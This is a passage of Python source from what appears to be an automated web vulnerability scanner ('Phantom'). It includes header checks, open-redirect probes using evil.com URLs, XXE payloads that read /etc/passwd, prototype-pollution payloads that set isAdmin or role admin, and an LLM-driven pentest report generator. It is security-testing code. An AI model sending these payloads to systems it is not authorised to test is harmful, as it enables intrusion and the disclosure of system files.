                "proof": f"[Confidence: {confidence}%] {v.get('proof', 'Architectural analysis')}",
                "cwe": v.get("cwe", ""),
            }, email)

            await _emit_agent_message(scan_id, "Architecture Analyzer", "Report Agent",
                f"Hypothesized {capped_severity.upper()} vuln ({confidence}% confidence): {v.get('vulnType')} at {v.get('endpoint')}",
                "alert" if capped_severity in ("high", "critical") else "finding")

    except Exception as e:
        print(f"[architecture-analyzer-error] {e}")
        traceback.print_exc()


async def _check_security_headers_deep(attack_surface: AttackSurface, state: ScanState, scan_id: str, target_url: str, email: str):
    """Deep security header analysis — root check + per-endpoint inconsistency detection."""
    required_headers = {
        "strict-transport-security": ("Missing HSTS", "medium", "CWE-319"),
        "x-content-type-options": ("Missing X-Content-Type-Options", "low", "CWE-16"),
        "x-frame-options": ("Missing X-Frame-Options (Clickjacking)", "medium", "CWE-1021"),
        "content-security-policy": ("Missing Content-Security-Policy", "medium", "CWE-16"),
    }

    severity_bump = {"low": "medium", "medium": "high", "high": "critical", "critical": "critical"}

    await _emit_agent_message(scan_id, "Header Analyzer", "Recon",
        "Analyzing security headers across all discovered endpoints.", "request")

    await _emit_attempt(scan_id, "/", "GET", "Security Headers", "Deep header analysis")

    # 1. Root check (backward compat)
    for header, (vuln_type, severity, cwe) in required_headers.items():
        if header not in attack_surface.headers:
            await state.add_vuln({
                "vulnType": vuln_type,
                "severity": severity,
                "endpoint": "/",
                "method": "GET",
                "payload": f"Header '{header}' not present",
                "proof": f"Response missing security header: {header}",
                "cwe": cwe,
            }, email)

    # 2. Per-endpoint inconsistency detection
    ep_headers = attack_surface.endpoint_headers
    if len(ep_headers) < 2:
        await _emit_agent_message(scan_id, "Header Analyzer", "Report Agent",
            f"Header analysis complete. Checked {len(ep_headers)} endpoint(s).", "finding")
        return

    # Prioritize auth endpoints, then sample up to 10 others
    auth_paths = [p for p in ep_headers if any(w in p.lower() for w in
                  ["login", "signin", "signup", "register", "auth", "oauth", "admin"])]
    other_paths = [p for p in ep_headers if p not in auth_paths][:10]
    check_paths = list(set(auth_paths + other_paths))

    if not check_paths:
        check_paths = list(ep_headers.keys())[:10]

    inconsistencies_found = 0
    for header, (vuln_type, base_severity, cwe) in required_headers.items():
        present_on = [p for p in check_paths if header in ep_headers.get(p, {})]
        missing_from = [p for p in check_paths if header not in ep_headers.get(p, {})]

        # Inconsistency: header present on some paths but missing from others
        if present_on and missing_from:
            bumped_severity = severity_bump.get(base_severity, base_severity)
            present_str = ", ".join(present_on[:3])
            missing_str = ", ".join(missing_from[:3])
            await state.add_vuln({
                "vulnType": f"Inconsistent {vuln_type}",
                "severity": bumped_severity,
                "endpoint": missing_from[0],
                "method": "GET",
                "payload": f"Header '{header}' inconsistent across endpoints",
                "proof": f"Present on [{present_str}] but missing from [{missing_str}]",
                "cwe": cwe,
            }, email)
            inconsistencies_found += 1

    await _emit_agent_message(scan_id, "Header Analyzer", "Report Agent",
        f"Header analysis complete. Checked {len(check_paths)} endpoints, found {inconsistencies_found} inconsistencies.",
        "finding" if inconsistencies_found > 0 else "request")


async def _analyze_open_redirect(attack_surface: AttackSurface, state: ScanState, scan_id: str, target_url: str, email: str):
    """Test for open redirect vulnerabilities on redirect/callback parameters."""
    redirect_params = ["redirect", "next", "url", "return", "returnTo", "goto", "dest",
                       "destination", "redir", "redirect_uri", "continue", "target", "callback"]
    test_results = []

    async with httpx.AsyncClient(follow_redirects=False, timeout=12,
                                  headers={"User-Agent": "Mozilla/5.0 Phantom/1.0"}) as client:
        for ep in attack_surface.endpoints:
            path = ep.get("path", "/")
            params = ep.get("params", [])
            full_url = f"{target_url.rstrip('/')}{path}"

            # Check if any param suggests redirect
            target_params = [p for p in params if p.lower() in redirect_params]
            path_suggests = any(w in path.lower() for w in ["login", "auth", "redirect", "callback", "return", "logout"])

            if not target_params and not path_suggests:
                continue

            test_urls = [
                "https://evil.com",
                "//evil.com",
                "https://evil.com@legitimate.com",
                "/\\evil.com",
                "https://legitimate.com.evil.com",
                "javascript:alert(1)",
            ]

            param_names = target_params if target_params else redirect_params[:4]
            for param_name in param_names:
                for evil_url in test_urls:
                    await _emit_attempt(scan_id, path, "GET", "Open Redirect", evil_url)
                    try:
                        resp = await client.get(full_url, params={param_name: evil_url}, timeout=10)
                        location = resp.headers.get("location", "")

                        test_results.append({
                            "endpoint": path, "method": "GET",
                            "payload": f"{param_name}={evil_url}",
                            "status": resp.status_code,
                            "location": location,
                            "body_snippet": resp.text[:300],
                        })

                        if resp.status_code in (301, 302, 303, 307, 308):
                            if "evil.com" in location:
                                await state.add_vuln({
                                    "vulnType": "Open Redirect",
                                    "severity": "medium",
                                    "endpoint": path,
                                    "method": "GET",
                                    "payload": f"{param_name}={evil_url}",
                                    "proof": f"Redirect to attacker-controlled URL: Location: {location} (HTTP {resp.status_code})",
                                    "cwe": "CWE-601",
                                }, email)
                                break
                    except Exception:
                        continue

    await _claude_analyze(scan_id, "Open Redirect", test_results, state, email)


async def _analyze_xxe(attack_surface: AttackSurface, state: ScanState, scan_id: str, target_url: str, email: str):
    """Test for XML External Entity injection on endpoints accepting XML."""
    xxe_payloads = [
        # Classic XXE
        ('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
         ["root:x:0", "root:*:0", "daemon:"]),
        # XXE via parameter entity
        ('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "file:///etc/hostname">%xxe;]><foo>test</foo>',
         []),
        # Blind XXE with error
        ('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///nonexistent">]><foo>&xxe;</foo>',
         ["no such file", "failed to open", "i/o error", "filenotfound"]),
        # XXE via SVG
        ('<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>',
         []),
    ]

    test_results = []
    xml_content_types = ["application/xml", "text/xml", "application/soap+xml", "application/xhtml+xml"]

    async with httpx.AsyncClient(follow_redirects=True, timeout=12,
                                  headers={"User-Agent": "Mozilla/5.0 Phantom/1.0"}) as client:
        # Find endpoints that might accept XML
        xml_endpoints = []
        for ep in attack_surface.endpoints:
            ct = ep.get("contentType", "")
            path = ep.get("path", "")
            if any(x in ct.lower() for x in ["xml", "soap"]):
                xml_endpoints.append(ep)
            elif any(w in path.lower() for w in ["xml", "soap", "feed", "rss", "upload", "import", "parse"]):
                xml_endpoints.append(ep)

        # Also test forms with file upload
        for form in attack_surface.forms:
            fields = form.get("fields", [])
            has_file = any(
                (f.get("type", "") == "file" if isinstance(f, dict) else False)
                for f in fields
            )
            if has_file:
                xml_endpoints.append({"path": form.get("action", ""), "method": "POST"})

        # Test all API endpoints with XML content type
        for ep in attack_surface.endpoints[:30]:
            path = ep.get("path", "")
            if re.match(r'^/(api|rest|v\d+)/', path):
                xml_endpoints.append(ep)

        tested = set()
        for ep in xml_endpoints:
            path = ep.get("path", "/")
            if path in tested:
                continue
            tested.add(path)
            full_url = path if path.startswith("http") else f"{target_url.rstrip('/')}{path}"

            for xml_payload, indicators in xxe_payloads:
                await _emit_attempt(scan_id, path, "POST", "XXE", xml_payload[:60])
                try:
                    resp = await client.post(
                        full_url,
                        content=xml_payload.encode(),
                        headers={"Content-Type": "application/xml", "User-Agent": "Mozilla/5.0 Phantom/1.0"},
                        timeout=10
                    )
                    body = resp.text.lower()

                    test_results.append({
                        "endpoint": path, "method": "POST",
                        "payload": xml_payload[:200],
                        "status": resp.status_code,
                        "body_snippet": body[:500],
                        "content_type": resp.headers.get("content-type", ""),
                    })

                    if indicators and any(ind in body for ind in indicators):
                        await state.add_vuln({
                            "vulnType": "XML External Entity (XXE)",
                            "severity": "critical",
                            "endpoint": path,
                            "method": "POST",
                            "payload": xml_payload[:300],
                            "proof": f"XXE payload triggered file disclosure (HTTP {resp.status_code})",
                            "cwe": "CWE-611",
                        }, email)
                        break

                    # Check for XML parsing errors (indicates XML is processed)
                    xml_error_indicators = ["xml parsing", "sax", "xml error", "entity", "dtd", "doctype"]
                    if any(ind in body for ind in xml_error_indicators):
                        test_results[-1]["xml_processed"] = True

                except Exception:
                    continue

    await _claude_analyze(scan_id, "XXE", test_results, state, email)


async def _analyze_prototype_pollution(attack_surface: AttackSurface, state: ScanState, scan_id: str, target_url: str, email: str):
    """Test for prototype pollution in Node.js/JavaScript applications."""
    # Only run if tech stack suggests JavaScript backend
    tech = attack_surface.tech_stack
    is_js_backend = any(t.lower() in str(tech).lower() for t in ["node", "express", "next", "nuxt", "koa", "fastify", "nest"])

    if not is_js_backend and not any("application/json" in ep.get("contentType", "") for ep in attack_surface.endpoints[:20]):
        return  # Skip for non-JS backends

    pollution_payloads = [
        {"__proto__": {"polluted": "true"}},
        {"constructor": {"prototype": {"polluted": "true"}}},
        {"__proto__": {"isAdmin": True}},
        {"__proto__": {"status": 200}},
        {"__proto__": {"role": "admin"}},
    ]

    test_results = []

    async with httpx.AsyncClient(follow_redirects=True, timeout=12,
                                  headers={"User-Agent": "Mozilla/5.0 Phantom/1.0"}) as client:
        api_endpoints = [ep for ep in attack_surface.endpoints
                        if re.match(r'^/(api|rest|v\d+)/', ep.get("path", ""))]

        for ep in api_endpoints[:20]:
            path = ep.get("path", "/")
            full_url = f"{target_url.rstrip('/')}{path}"

            for payload in pollution_payloads:
                await _emit_attempt(scan_id, path, "POST", "Prototype Pollution", json.dumps(payload)[:60])
                try:
                    # Send the pollution payload
                    resp = await client.post(full_url, json=payload, timeout=10)

                    test_results.append({
                        "endpoint": path, "method": "POST",
                        "payload": json.dumps(payload),
                        "status": resp.status_code,
                        "body_snippet": resp.text[:500],
                    })

                    # Check if pollution affected the response
                    if resp.status_code == 200:
                        try:
                            data = resp.json()
                            if isinstance(data, dict) and data.get("polluted") == "true":
                                await state.add_vuln({
                                    "vulnType": "Prototype Pollution",
                                    "severity": "high",
                                    "endpoint": path,
                                    "method": "POST",
                                    "payload": json.dumps(payload),
                                    "proof": f"__proto__ pollution reflected in response — polluted property appeared (HTTP {resp.status_code})",
                                    "cwe": "CWE-1321",
                                }, email)
                                break
                        except Exception:
                            pass

                    # Also check if a subsequent GET reflects pollution
                    try:
                        check_resp = await client.get(full_url, timeout=8)
                        if check_resp.status_code == 200:
                            try:
                                check_data = check_resp.json()
                                if isinstance(check_data, dict) and check_data.get("polluted") == "true":
                                    await state.add_vuln({
                                        "vulnType": "Prototype Pollution",
                                        "severity": "high",
                                        "endpoint": path,
                                        "method": "POST",
                                        "payload": json.dumps(payload),
                                        "proof": f"Server-side prototype pollution: polluted property persists across requests",
                                        "cwe": "CWE-1321",
                                    }, email)
                                    break
                            except Exception:
                                pass
                    except Exception:
                        pass

                except Exception:
                    continue

        # Test merge/update endpoints specifically
        merge_paths = [ep.get("path", "") for ep in attack_surface.endpoints
                      if any(w in ep.get("path", "").lower() for w in ["merge", "update", "patch", "settings", "config", "preferences"])]
        for path in merge_paths[:10]:
            full_url = f"{target_url.rstrip('/')}{path}"
            deep_payload = {"a": {"__proto__": {"polluted": "true"}}}
            try:
                resp = await client.put(full_url, json=deep_payload, timeout=10)
                test_results.append({
                    "endpoint": path, "method": "PUT",
                    "payload": json.dumps(deep_payload),
                    "status": resp.status_code,
                    "body_snippet": resp.text[:500],
                })
            except Exception:
                continue

    await _claude_analyze(scan_id, "Prototype Pollution", test_results, state, email)


SEVERITY_EMOJI = {"critical": "🔴", "high": "🟠", "medium": "🟡", "low": "🔵"}
CVSS_ESTIMATE = {"critical": "9.0–10.0", "high": "7.0–8.9", "medium": "4.0–6.9", "low": "0.1–3.9"}


async def _generate_report(target_url: str, attack_surface: AttackSurface, state: ScanState, start_time: float) -> str:
    """Generate a professional pentest report using Claude for deep analysis."""
    duration = time.time() - start_time
    parsed = urlparse(target_url)
    hostname = parsed.hostname or target_url
    confirmed_vulns = state.confirmed_vulns

    # Separate confirmed vs hypothesized
    confirmed = [v for v in confirmed_vulns if not v.get("vulnType", "").startswith("Hypothesized")]
    hypothesized = [v for v in confirmed_vulns if v.get("vulnType", "").startswith("Hypothesized")]

    by_sev = {}
    for v in confirmed_vulns:
        s = v.get("severity", "medium")
        by_sev[s] = by_sev.get(s, 0) + 1

    risk_score = min(100, sum(SEVERITY_WEIGHTS.get(v.get("severity", "medium"), 2) for v in confirmed_vulns))

    # Build the structured data payload for Claude
    report_data = {
        "target": target_url,
        "hostname": hostname,
        "date": datetime.utcnow().strftime('%Y-%m-%d %H:%M UTC'),
        "duration_seconds": int(duration),
        "risk_score": risk_score,
        "tech_stack": attack_surface.tech_stack,
        "endpoints_count": len(attack_surface.endpoints),
        "forms_count": len(attack_surface.forms),
        "api_routes_count": len(attack_surface.api_routes),
        "auth_flows_count": len(attack_surface.auth_flows),
        "subdomains": [
            {"name": s.get("subdomain", ""), "status": s.get("statusCode", "?")} if isinstance(s, dict)
            else {"name": str(s), "status": "?"}
            for s in attack_surface.subdomains
        ],
        "header_coverage": _compute_header_coverage(attack_surface),
        "severity_counts": by_sev,
        "confirmed_findings": confirmed,
        "hypothesized_findings": hypothesized,
        "raw_evidence": state.raw_evidence,
        "sample_endpoints": [
            {"path": ep.get("path"), "method": ep.get("method"), "status": ep.get("statusCode"), "auth": ep.get("authRequired")}
            for ep in attack_surface.endpoints[:30]
        ],
    }

    # Enrich with compliance context
    try:
        from routes.findings import enrich_finding, get_compliance_summary
        enriched = [enrich_finding(v, i) for i, v in enumerate(confirmed_vulns)]
        report_data["compliance_summary"] = get_compliance_summary(enriched)
        report_data["compliance_per_finding"] = [
            {"id": e["id"], "cwe": e["cwe"], "compliance": e["compliance"]}
            for e in enriched if any(e["compliance"][fw] for fw in ("iso27001", "hipaa", "soc2"))
        ]
    except Exception:
        pass

    report_json = json.dumps(report_data, indent=2, default=str)[:25000]

    system = """You are a senior penetration testing report writer producing a professional security assessment deliverable.

Your report will be read by CTOs, CISOs, and engineering leads. It must be technically precise, evidence-based, and actionable.

## Report Structure (follow this EXACTLY as markdown):

### 1. Header Section
Use a markdown table with: Target, Date, Duration, Method (Autonomous black-box), Risk Score (X/100)

### 2. Executive Summary
2-3 paragraphs. Cover: scope of assessment, methodology (autonomous black-box with browser agent crawling, subdomain enumeration, parallel vulnerability analysis), key findings overview, overall risk posture. Be specific — cite actual numbers (endpoints, subdomains, vulns by severity).

### 3. Risk Matrix
Markdown table with Severity, Count, CVSS Range. Use emoji indicators: 🔴 CRITICAL, 🟠 HIGH, 🟡 MEDIUM, 🔵 LOW.

### 4. Reconnaissance Summary
- Technology Stack (from detected tech)
- Attack Surface table (endpoints, forms, API routes, auth flows, subdomains)
- Live Subdomains with status codes (if any)
- Security Header Coverage percentage

### 5. Confirmed Findings (grouped by category)
For EACH confirmed finding:
- Finding ID (F-1, F-2...) with severity emoji and title
- Metadata table: Severity with CVSS range, Endpoint, CWE
- **Reproduction Steps**: Step-by-step how to reproduce (use curl commands or HTTP request format). Include the full URL, method, headers, and payload.
- **Proof of Vulnerability**: What was observed in the response — cite HTTP status codes, specific response content, header values, or timing data from the raw evidence. Quote actual response snippets where available.
- **Root Cause Analysis**: WHY this vulnerability exists — explain the underlying technical issue (e.g., "The server does not set the X-Frame-Options header because the CDN/reverse proxy is not configured to inject security headers on this route" or "The /callback endpoint follows redirects to arbitrary URLs without validating the destination against an allowlist").
- **Business Impact**: What an attacker could achieve by exploiting this (data theft, session hijacking, phishing, etc.)
- **Remediation**: Specific, actionable fix with code examples where appropriate.

### 6. Hypothesized Vulnerabilities
For EACH hypothesized finding:
- Finding ID (H-1, H-2...) with severity emoji
- Confidence percentage
- What pattern was detected and why it's suspicious
- How to manually verify this finding
- Recommended remediation

### 7. Compliance Impact Assessment
For each applicable framework (ISO 27001, HIPAA, SOC 2), list:
- **ISO/IEC 27001:2022** — Which Annex A controls are violated by the findings (e.g., A.14.2.5, A.9.4.1). Map each finding to the specific control.
- **HIPAA Security Rule** — Which sections are implicated (e.g., §164.312(a)(1) Access Control, §164.312(e)(1) Transmission Security). Explain how each finding could impact ePHI.
- **SOC 2 Type II** — Which Trust Services Criteria are affected (e.g., CC6.1, CC6.6, CC7.2).

Present as a table: Finding ID | Framework | Control/Section | Impact Description.

### 8. Recommendations
Numbered, prioritized by severity. Tag as [IMMEDIATE], [SHORT-TERM], or [LONG-TERM]. Be specific to the actual findings — no generic boilerplate.

## Rules:
- Use ONLY evidence from the data provided. Never fabricate response content.
- When quoting response data, use the raw_evidence field for actual HTTP response snippets.
- Reproduction steps must use real URLs derived from the target and endpoint paths.
- Root cause analysis should be specific to the tech stack and endpoint behavior observed.
- Every finding MUST have reproduction steps, proof, root cause, impact, and remediation.
- For security header findings, show the exact curl command to verify and the expected vs actual response.
- Use proper markdown: tables, code blocks (```), bold, headers. The report will be rendered as markdown."""

    prompt = f"Generate a comprehensive penetration test report from this scan data:\n\n{report_json}"

    try:
        report = await asyncio.to_thread(call_sonnet, prompt, system)
        return report
    except Exception as e:
        print(f"[report-gen-error] Claude report generation failed: {e}, falling back to static report")
        traceback.print_exc()
        return _generate_report_fallback(target_url, attack_surface, confirmed_vulns, start_time, risk_score, by_sev)


def _compute_header_coverage(attack_surface: AttackSurface) -> dict:
    """Compute header coverage stats for report."""
    ep_headers = attack_surface.endpoint_headers
    if not ep_headers:
        return {"endpoints_checked": 0, "coverage_pct": 0}
    required = ["strict-transport-security", "x-content-type-options", "x-frame-options", "content-security-policy"]
    present = 0
    total = len(ep_headers) * len(required)
    for path, hdrs in ep_headers.items():
        present += sum(1 for h in required if h in hdrs)
    return {
        "endpoints_checked": len(ep_headers),
        "coverage_pct": int(present / total * 100) if total else 0,
        "present": present,
        "total": total,
    }


def _generate_report_fallback(target_url: str, attack_surface: AttackSurface, confirmed_vulns: list, start_time: float, risk_score: int, by_sev: dict) -> str:
    """Static fallback report if Claude generation fails."""
    duration = time.time() - start_time
    hostname = urlparse(target_url).hostname or target_url
    lines = [
        f"# Phantom Security Assessment — {hostname}",
        "",
        f"**Target:** `{target_url}`  ",
        f"**Date:** {datetime.utcnow().strftime('%Y-%m-%d %H:%M UTC')}  ",
        f"**Duration:** {duration:.0f}s  ",
        f"**Risk Score:** {risk_score}/100  ",
        "",
        "---",
        "",
    ]
    for i, v in enumerate(confirmed_vulns, 1):
        sev = v.get("severity", "medium")
        lines.extend([
            f"### {SEVERITY_EMOJI.get(sev, '')} F-{i}: {v.get('vulnType', 'Unknown')} [{sev.upper()}]",
            "",
            f"**Endpoint:** `{v.get('method', 'GET')} {v.get('endpoint', '?')}`  ",
            f"**CWE:** {v.get('cwe', 'N/A')}  ",
            f"**Payload:** `{v.get('payload', 'N/A')}`  ",
            f"**Evidence:** {v.get('proof', 'N/A')}  ",
            "",
        ])
    # Compliance section in fallback
    try:
        from routes.findings import enrich_finding, get_compliance_summary
        enriched = [enrich_finding(v, i) for i, v in enumerate(confirmed_vulns)]
        summary = get_compliance_summary(enriched)
        lines.extend(["---", "", "## Compliance Impact", ""])
        lines.append("| Finding | Framework | Control | Impact |")
        lines.append("|---------|-----------|---------|--------|")
        for e in enriched:
            for item in e["compliance"]["iso27001"]:
                lines.append(f"| {e['id']} | ISO 27001 | {item['control']} — {item['title']} | {item['detail']} |")
            for item in e["compliance"]["hipaa"]:
                lines.append(f"| {e['id']} | HIPAA | {item['section']} — {item['title']} | {item['detail']} |")
            for item in e["compliance"]["soc2"]:
                lines.append(f"| {e['id']} | SOC 2 | {item['criteria']} — {item['title']} | {item['detail']} |")
        lines.append("")
        lines.append(f"**ISO 27001:** {summary['iso27001']['controls_violated']} controls violated  ")
        lines.append(f"**HIPAA:** {summary['hipaa']['sections_violated']} sections violated  ")
        lines.append(f"**SOC 2:** {summary['soc2']['criteria_violated']} criteria violated  ")
        lines.append("")
    except Exception:
        pass

    lines.append(f"\n*Generated by Phantom — {datetime.utcnow().strftime('%Y-%m-%d %H:%M UTC')}*")
    return "\n".join(lines)
